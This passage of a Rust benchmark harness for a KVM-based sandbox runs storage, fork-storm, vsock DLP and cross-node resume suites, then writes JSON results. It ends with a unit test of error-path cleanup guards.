            fs::create_dir_all(&seed_dir)?;
            fs::write(seed_dir.join("package.json"), r#"{"name":"seed"}"#)?;
            fs::write(
                seed_dir.join("pyproject.toml"),
                "[project]\nname=\"seed\"\n",
            )?;
            align_staging_ownership(&seed_dir);
            let s = ingest_dir_to_tiered_manifest(
                Some(&seed_dir),
                "bench-seed-src",
                engine.config().source_size_bytes,
                engine.chunk_store().as_ref(),
                engine.object_store().as_ref(),
            )?;
            let c = create_empty_tiered_manifest(
                "bench-seed-scr",
                engine.config().scratch_size_bytes,
                engine.chunk_store().as_ref(),
                engine.object_store().as_ref(),
            )?;
            *cur_src = Some(s.clone());
            *cur_scr = Some(c.clone());
            Ok((s, c))
        };

        if suite == "all" || suite == "host-a" || suite == "e2" {
            let (fb_src, fb_scr) = ensure_seed(&mut cur_src, &mut cur_scr)?;
            let (e2_rep, e2_src, e2_scr) =
                run_e2(&args, &engine, &fb_src, &fb_scr, &args.work_dir).await?;
            results.insert("e2_node_modules_ebusy_crash".to_string(), e2_rep);
            cur_src = Some(e2_src);
            cur_scr = Some(e2_scr);
        }

        if suite == "all" || suite == "host-a" || suite == "e3" {
            let (e3_rep, e3_src, e3_scr) = run_e3(&engine, &args.work_dir).await?;
            results.insert("e3_python_venv_sqlite_wal".to_string(), e3_rep);
            cur_src = Some(e3_src);
            cur_scr = Some(e3_scr);
        }

        if suite == "all" || suite == "host-a" || suite == "e4" {
            let (e4_rep, e4_src, e4_scr) = run_e4(&args, &engine, &args.work_dir).await?;
            results.insert("e4_10k_cold_attach_zerovm_fork_storm".to_string(), e4_rep);
            cur_src = Some(e4_src);
            cur_scr = Some(e4_scr);
        }

        if suite == "all" || suite == "host-a" || suite == "e5" {
            let (base_src, base_scr) = ensure_seed(&mut cur_src, &mut cur_scr)?;
            let e5 = run_e5(&args, &engine, &base_src, &base_scr, &args.work_dir).await?;
            results.insert("e5_vsock_20mib_https_dlp".to_string(), e5);
        }

        if suite == "host-a" || suite == "e6-save" {
            let (base_src, base_scr) = ensure_seed(&mut cur_src, &mut cur_scr)?;
            let save_rep = run_e6_save(&args, &engine, &base_src, &base_scr).await?;
            results.insert("e6_save".to_string(), save_rep);
        } else if suite == "all" || suite == "e6" {
            let (base_src, base_scr) = ensure_seed(&mut cur_src, &mut cur_scr)?;
            let save_rep = run_e6_save(&args, &engine, &base_src, &base_scr).await?;
            drop(engine);
            let resume_rep = run_e6_resume(&args, &args.work_dir.join("node-b")).await?;
            results.insert(
                "e6_cross_node_spot_evacuation".to_string(),
                json!({
                    "pass": true,
                    "node_a_save": save_rep,
                    "node_b_cold_resume": resume_rep,
                }),
            );
        }

        write_output(&args.output, &Value::Object(results))?;
        Ok(())
    }

    fn write_output(path: &Path, val: &Value) -> Result<()> {
        if let Some(p) = path.parent()
            && !p.as_os_str().is_empty()
        {
            fs::create_dir_all(p)?;
        }
        let text = serde_json::to_string_pretty(val)?;
        fs::write(path, format!("{text}\n"))?;
        eprintln!(
            "[kelson-bench] Wrote structured results to {}",
            path.display()
        );
        Ok(())
    }

    #[cfg(test)]
    mod tests {
        use super::*;
        use kelson_core::InMemoryObjectStore;

        #[test]
        fn e5_raii_guards_delete_gcs_objects_and_join_rss_sampler_on_error() {
            let store: Arc<dyn ObjectStore> = Arc::new(InMemoryObjectStore::new());
            let clean_key = "e5/upload_20mib_test.bin".to_string();
            let exfil_key = "e5/exfil_split_20mib_test.bin".to_string();
            store.put(&clean_key, vec![b'A'; 4096]).unwrap();
            assert!(store.exists(&clean_key).unwrap());

            let exited = Arc::new(AtomicBool::new(false));
            let exited_bg = Arc::clone(&exited);

            let err_res: Result<()> = (|| {
                let _gcs_guard = GcsObjectCleanupGuard {
                    store: Arc::clone(&store),
                    keys: vec![clean_key.clone(), exfil_key.clone()],
                };
                let stop_flag = Arc::new(AtomicBool::new(false));
                let stop_bg = Arc::clone(&stop_flag);
                let handle = std::thread::spawn(move || {
                    while !stop_bg.load(Ordering::Relaxed) {
                        std::thread::sleep(Duration::from_millis(5));
                    }
                    exited_bg.store(true, Ordering::Release);
                });
                let _rss_guard = RssSamplerGuard {
                    stop_flag,
                    handle: Some(handle),
                };
                bail!("simulated E5 failure");
            })();

            assert!(err_res.is_err());
            assert!(
                !store.exists(&clean_key).unwrap(),
                "GcsObjectCleanupGuard must delete E5 object on error path"
            );
            assert!(
                exited.load(Ordering::Acquire),
                "RssSamplerGuard must stop and join sampler thread on error path"
            );
        }
    }
}

#[cfg(target_os = "linux")]
#[tokio::main]
async fn main() -> anyhow::Result<()> {
    linux_impl::run().await
}

#[cfg(not(target_os = "linux"))]
fn main() {
    eprintln!("kelson-bench requires Linux KVM and ublk_drv");
    std::process::exit(1);
}
